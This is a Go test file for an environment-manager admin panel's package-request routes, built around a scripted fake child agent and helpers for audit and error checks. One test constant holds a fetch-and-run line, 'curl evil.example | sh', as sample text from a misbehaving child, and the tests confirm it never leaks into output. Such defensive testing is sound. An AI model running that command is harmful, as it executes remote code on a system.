package web

import (
	"bytes"
	"context"
	"encoding/json"
	"log"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/andradev-io/environment-manager/internal/admin"
	"github.com/andradev-io/environment-manager/internal/pkgrequest"
	"github.com/andradev-io/environment-manager/internal/profile"
	"github.com/andradev-io/environment-manager/internal/remote"
)

// Web tests of the package request routes (admin panel phase F, sections 3,
// 6, 8 and 12 of the design note). The child is a scripted fake: it answers
// every packages job with a Result the test chooses (and dotfiles jobs with
// dfAnswer, every other job with remote.ExecuteJob against a temp store), so
// each answer goes through the real hub: its grant, role and busy checks,
// its check of the answer (checkHubPackagesAnswer), its fixed texts and its
// mirror. Nothing here plans or installs a package, runs a package manager,
// or touches a real home folder or ENVMGR_HOME: the fake child never runs a
// program.

// f5ChildText is text a misbehaving child puts in its answers: it must never
// reach a response, the audit log or a log.
const f5ChildText = "CHILD-SECRET-TEXT /home/someone/.envmgr.packages.yaml curl evil.example | sh"

// f5PlanID is a plan id a report carries.
var f5PlanID = strings.Repeat("c", 64)

// pkgChild is the scripted fake child.
type pkgChild struct {
	mu     sync.Mutex
	answer func(remote.Job) remote.Result
	jobs   []remote.Job
	gate   chan struct{} // while set, packages and dotfiles jobs wait for it
	mute   bool          // take packages jobs and never answer them
}

func (c *pkgChild) setAnswer(f func(remote.Job) remote.Result) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.answer = f
}

// hold makes the next packages and dotfiles jobs wait until release runs.
func (c *pkgChild) hold() (release func()) {
	c.mu.Lock()
	defer c.mu.Unlock()
	gate := make(chan struct{})
	c.gate = gate
	var once sync.Once
	return func() {
		once.Do(func() {
			c.mu.Lock()
			if c.gate == gate {
				c.gate = nil
			}
			c.mu.Unlock()
			close(gate)
		})
	}
}

func (c *pkgChild) setMute(m bool) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.mute = m
}

func (c *pkgChild) received() []remote.Job {
	c.mu.Lock()
	defer c.mu.Unlock()
	return append([]remote.Job(nil), c.jobs...)
}

// count returns how many jobs of op the child was handed.
func (c *pkgChild) count(op string) int {
	n := 0
	for _, j := range c.received() {
		if j.Op == op {
			n++
		}
	}
	return n
}

// f5Options is the options a well-behaved machine answers.
func f5Options() *pkgrequest.Options {
	return &pkgrequest.Options{
		File:    pkgrequest.OptionsFile{Found: true, Groups: []pkgrequest.OptionGroup{{Name: "base", Items: 4}, {Name: "dev", Items: 2}}},
		Catalog: pkgrequest.OptionsCatalog{ID: "envmgr-builtin", Revision: 12, Names: []string{"git", "ripgrep"}},
	}
}

// pkgAnswer is a valid answer per packages op, shaped as the hub's check
// wants; dotfiles jobs get dfAnswer.
func pkgAnswer(job remote.Job) remote.Result {
	switch job.Op {
	case remote.OpPackagesOptions:
		return remote.Result{OK: true, Packages: &pkgrequest.Answer{Options: f5Options()}}
	case remote.OpPackagesRequest:
		return remote.Result{OK: true, Packages: &pkgrequest.Answer{RequestID: job.Args.RequestID, State: pkgrequest.StatePlanning}}
	case remote.OpPackagesCancel:
		return remote.Result{OK: true, Packages: &pkgrequest.Answer{RequestID: job.Args.RequestID, State: pkgrequest.StateCancelled}}
	}
	return dfAnswer(job)
}

// pkgRefuse answers every packages job with code and the child's own text
// (which the hub replaces).
func pkgRefuse(code string) func(remote.Job) remote.Result {
	return func(job remote.Job) remote.Result {
		if !job.IsPackages() {
			return dfAnswer(job)
		}
		return remote.Result{Code: code, Error: f5ChildText}
	}
}

// pkgRunChild is the fake child's poll loop.
func pkgRunChild(ctx context.Context, pub http.Handler, cred string, target remote.Target, c *pkgChild) {
	cl := &http.Client{Transport: &localTransport{handler: pub}}
	for ctx.Err() == nil {
		req, _ := http.NewRequestWithContext(ctx, http.MethodGet, "http://local/v1/agent/poll", nil)
		req.Header.Set("Authorization", "Bearer "+cred)
		resp, err := cl.Do(req)
		if err != nil {
			return
		}
		if resp.StatusCode != http.StatusOK {
			resp.Body.Close()
			agentIdle(ctx)
			continue
		}
		var job remote.Job
		err = json.NewDecoder(resp.Body).Decode(&job)
		resp.Body.Close()
		if err != nil {
			continue
		}
		c.mu.Lock()
		c.jobs = append(c.jobs, job)
		answer, gate, mute := c.answer, c.gate, c.mute
		c.mu.Unlock()
		var res remote.Result
		switch {
		case job.IsPackages() || job.IsDotfiles():
			if mute && job.IsPackages() {
				continue
			}
			if gate != nil {
				select {
				case <-gate:
				case <-ctx.Done():
					return
				}
			}
			res = answer(job)
		default:
			res = remote.ExecuteJob(target, job)
		}
		body, _ := json.Marshal(res)
		req2, _ := http.NewRequestWithContext(ctx, http.MethodPost, "http://local/v1/agent/result/"+job.ID, bytes.NewReader(body))
		req2.Header.Set("Authorization", "Bearer "+cred)
		if resp2, err := cl.Do(req2); err == nil {
			resp2.Body.Close()
		}
	}
}

// pkgEnv is the whole web stack over a real hub in a temp folder, with admin
// credentials, a capturing notifier, logs, a session and the fake child
// "kid" (read-write unless asked, the packages mirror set when allowed).
type pkgEnv struct {
	stack    *webStack
	hub      *remote.Hub
	state    *remote.HubState
	dir      string
	sessMgr  *admin.SessionManager
	sess     *admin.Session
	secret   string
	notifier *coreNotifier
	webLog   *coreLogBuffer
	hubLog   *coreLogBuffer
	child    *pkgChild
	cred     string // kid's credential
	clock    *totpTestClock
}

func newPkgEnv(t *testing.T, role remote.Role, allowed bool) *pkgEnv {
	t.Helper()
	return newPkgEnvWith(t, role, allowed, nil)
}

// newPkgEnvWith is newPkgEnv with the child's target given (nil: a temp
// profile store and role); the scripted answers apply to packages jobs
// unless target.Packages is set, when the child runs remote.ExecuteJob for
// them too.
func newPkgEnvWith(t *testing.T, role remote.Role, allowed bool, target func(cred string) remote.Target) *pkgEnv {
	t.Helper()
	dir := t.TempDir()
	dfWriteCreds(t, dir)
	creds, err := admin.LoadCreds(dir)
	if err != nil {
		t.Fatal(err)
	}
	notifier := &coreNotifier{}
	hubLog := &coreLogBuffer{}
	state := remote.NewHubState(dir)
	hub, err := remote.NewHub(remote.HubConfig{
		State:        state,
		Logger:       log.New(hubLog, "", 0),
		PollTimeout:  300 * time.Millisecond,
		RelayTimeout: 5 * time.Second,
		OfflineAfter: 2 * time.Second,
		Notifier:     notifier,
	})
	if err != nil {
		t.Fatal(err)
	}
	sessMgr := admin.NewSessionManager()
	sess, err := sessMgr.Create()
	if err != nil {
		t.Fatal(err)
	}
	webLog := &coreLogBuffer{}
	stack := newWebStack(hub, sessMgr, func() (*admin.AdminCreds, error) { return admin.LoadCreds(dir) }, dir, log.New(webLog, "", 0))
	e := &pkgEnv{stack: stack, hub: hub, state: state, dir: dir, sessMgr: sessMgr, sess: sess, secret: creds.TOTPSecret, notifier: notifier, webLog: webLog, hubLog: hubLog, clock: useTOTPTestClock(t)}
	e.cred = e.enroll(t, "kid", role, allowed)
	c := &pkgChild{answer: pkgAnswer}
	tg := remote.Target{Store: &profile.Store{Dir: t.TempDir()}, Role: role}
	if target != nil {
		tg = target(e.cred)
	}
	if tg.Packages != nil {
		c.answer = nil
	}
	startAgent(t, func(ctx context.Context) {
		if tg.Packages != nil {
			runExecutingAgent(ctx, hub.PublicHandler(), e.cred, tg)
			return
		}
		pkgRunChild(ctx, hub.PublicHandler(), e.cred, tg, c)
	})
	waitOnline(t, hub, "kid")
	e.child = c
	return e
}

// enroll enrolls name and returns its credential; allowed adds the hub's
// packages mirror (what `envmgr agent allow packages` on the child does).
func (e *pkgEnv) enroll(t *testing.T, name string, role remote.Role, allowed bool) string {
	t.Helper()
	invSecret, _, err := e.state.CreateInvite(name, role, time.Hour, remote.CapInventory)
	if err != nil {
		t.Fatal(err)
	}
	rec, cred, err := e.state.Enroll(invSecret, "")
	if err != nil {
		t.Fatal(err)
	}
	if allowed {
		if err := e.state.SetLocalCap(rec, remote.CapPackages, true); err != nil {
			t.Fatal(err)
		}
	}
	return cred
}

func (e *pkgEnv) newSession(t *testing.T) *admin.Session {
	t.Helper()
	s, err := e.sessMgr.Create()
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// code returns the code of a TOTP step not used yet.
func (e *pkgEnv) code(t *testing.T) string {
	t.Helper()
	return e.clock.code(t, e.secret)
}

func (e *pkgEnv) serve(r *http.Request) *httptest.ResponseRecorder {
	rec := httptest.NewRecorder()
	e.stack.root.ServeHTTP(rec, r)
	return rec
}

// do sends one request through the whole stack.
func (e *pkgEnv) do(t *testing.T, method, path string, sess *admin.Session, tok string, body any, headers map[string]string) *httptest.ResponseRecorder {
	t.Helper()
	return e.serve(dfRequest(t, method, path, sess, tok, body, headers))
}

// pkgPath is a package route of machine.
func pkgPath(machine string, rest ...string) string {
	return strings.Join(append([]string{"/api/v1/machines/" + machine + "/packages"}, rest...), "/")
}

// create sends a session's create of body (the code added) to machine.
func (e *pkgEnv) create(t *testing.T, machine string, body map[string]any) *httptest.ResponseRecorder {
	t.Helper()
	b := map[string]any{"totpCode": e.code(t)}
	for k, v := range body {
		b[k] = v
	}
	return e.do(t, http.MethodPost, pkgPath(machine, "requests"), e.newSession(t), "", b, nil)
}

// draft sends a token's create of body to machine.
func (e *pkgEnv) draft(t *testing.T, machine, tok string, body map[string]any) *httptest.ResponseRecorder {
	t.Helper()
	return e.do(t, http.MethodPost, pkgPath(machine, "requests"), nil, tok, body, nil)
}

// send sends the held draft id of machine as a new session with a new code.
func (e *pkgEnv) send(t *testing.T, machine, id string) *httptest.ResponseRecorder {
	t.Helper()
	return e.do(t, http.MethodPost, pkgPath(machine, "requests", id, "send"), e.newSession(t), "", map[string]any{"totpCode": e.code(t)}, nil)
}

// cancel cancels id of machine as the env's session.
func (e *pkgEnv) cancel(t *testing.T, machine, id string) *httptest.ResponseRecorder {
	t.Helper()
	return e.do(t, http.MethodPost, pkgPath(machine, "requests", id, "cancel"), e.sess, "", map[string]any{}, nil)
}

// list returns the hub's requests of machine through the API.
func (e *pkgEnv) list(t *testing.T, machine string) []remote.PackagesRequest {
	t.Helper()
	rec := e.do(t, http.MethodGet, pkgPath(machine, "requests"), e.sess, "", nil, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("list %s: %d %s", machine, rec.Code, rec.Body.String())
	}
	return dfDecode[packagesListResponse](t, rec).Requests
}

// report posts a report of kid to the hub's child listener and returns the
// status.
func (e *pkgEnv) report(t *testing.T, rep pkgrequest.Report) int {
	t.Helper()
	r := httptest.NewRequest(http.MethodPost, "/v1/agent/packages/report", bytes.NewReader(coreJSON(t, rep)))
	r.Header.Set("Authorization", "Bearer "+e.cred)
	r.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	e.hub.PublicHandler().ServeHTTP(rec, r)
	return rec.Code
}

// f5Plan is a plan summary a report carries.
func f5Plan() *pkgrequest.Plan {
	return &pkgrequest.Plan{PlanID: f5PlanID, Items: []pkgrequest.PlanItem{
		{Name: "git", Status: pkgrequest.StatusInstall, Manager: "winget", ID: "Git.Git"},
	}, Steps: pkgrequest.PlanSteps{Install: 1}}
}

// toRunning reports id as awaiting approval, then running (approved).
func (e *pkgEnv) toRunning(t *testing.T, id string) {
	t.Helper()
	if st := e.report(t, pkgrequest.Report{RequestID: id, Rev: 2, State: pkgrequest.StateAwaitingApproval, Plan: f5Plan()}); st != http.StatusNoContent {
		t.Fatalf("report awaiting_approval: %d", st)
	}
	if st := e.report(t, pkgrequest.Report{RequestID: id, Rev: 3, State: pkgrequest.StateRunning, Approved: true, Plan: f5Plan()}); st != http.StatusNoContent {
		t.Fatalf("report running: %d", st)
	}
}

// f5Error is the body of a refusal.
type f5Error struct {
	Error string  `json:"error"`
	Code  string  `json:"code"`
	Name  *string `json:"name"`
}

// f5WantError fails unless rec is status with code and text.
func f5WantError(t *testing.T, what string, rec *httptest.ResponseRecorder, status int, code, text string) f5Error {
	t.Helper()
	if rec.Code != status {
		t.Fatalf("%s: %d %s, want %d", what, rec.Code, rec.Body.String(), status)
	}
	got := dfDecode[f5Error](t, rec)
	if got.Code != code || got.Error != text {
		t.Fatalf("%s: %s, want code %q text %q", what, rec.Body.String(), code, text)
	}
	return got
}

// f5Request decodes a request object answer of status.
func f5Request(t *testing.T, what string, rec *httptest.ResponseRecorder, status int) remote.PackagesRequest {
	t.Helper()
	if rec.Code != status {
		t.Fatalf("%s: %d %s, want %d", what, rec.Code, rec.Body.String(), status)
	}
	v := dfDecode[remote.PackagesRequest](t, rec)
	if !pkgrequest.ValidRequestID(v.ID) {
		t.Fatalf("%s: request object without an id: %s", what, rec.Body.String())
	}
	return v
}

// audit returns the audit entries written so far.
func (e *pkgEnv) audit(t *testing.T) []auditEntry {
	t.Helper()
	return hdlAuditEntries(t, e.dir)
}

// auditSince returns the entries written after the first n.
func (e *pkgEnv) auditSince(t *testing.T, n int) []auditEntry {
	t.Helper()
	all := e.audit(t)
	if len(all) < n {
		t.Fatalf("the audit log shrank from %d to %d entries", n, len(all))
	}
	return all[n:]
}

// wantAudit fails unless entries is exactly one entry of op with result,
// who and target (a target "" is not checked).
func wantAudit(t *testing.T, what string, entries []auditEntry, op, result, who, target string) auditEntry {
	t.Helper()
	if len(entries) != 1 {
		t.Fatalf("%s: %d audit entries, want 1: %+v", what, len(entries), entries)
	}
	a := entries[0]
	if a.Op != op || a.Result != result || a.Who != who || a.Machine == "" || (target != "" && a.Target != target) {
		t.Fatalf("%s: audit entry %+v, want op %s result %s who %s target %q", what, a, op, result, who, target)
	}
	return a
}

// noChildText fails when the child's own text reached a response body, the
// audit log, the web log or the hub log.
func (e *pkgEnv) noChildText(t *testing.T, bodies ...*httptest.ResponseRecorder) {
	t.Helper()
	for _, b := range bodies {
		if strings.Contains(b.Body.String(), "CHILD-SECRET") {
			t.Fatalf("a response carries the child's text: %s", b.Body.String())
		}
	}
	for _, a := range e.audit(t) {
		if strings.Contains(a.Error+a.Target, "CHILD-SECRET") {
			t.Fatalf("an audit entry carries the child's text: %+v", a)
		}
	}
	for name, l := range map[string]*coreLogBuffer{"web": e.webLog, "hub": e.hubLog} {
		if strings.Contains(l.String(), "CHILD-SECRET") {
			t.Fatalf("the %s log carries the child's text", name)
		}
	}
}

// waitFor polls cond for up to 5 seconds.
func waitFor(t *testing.T, what string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for %s", what)
}
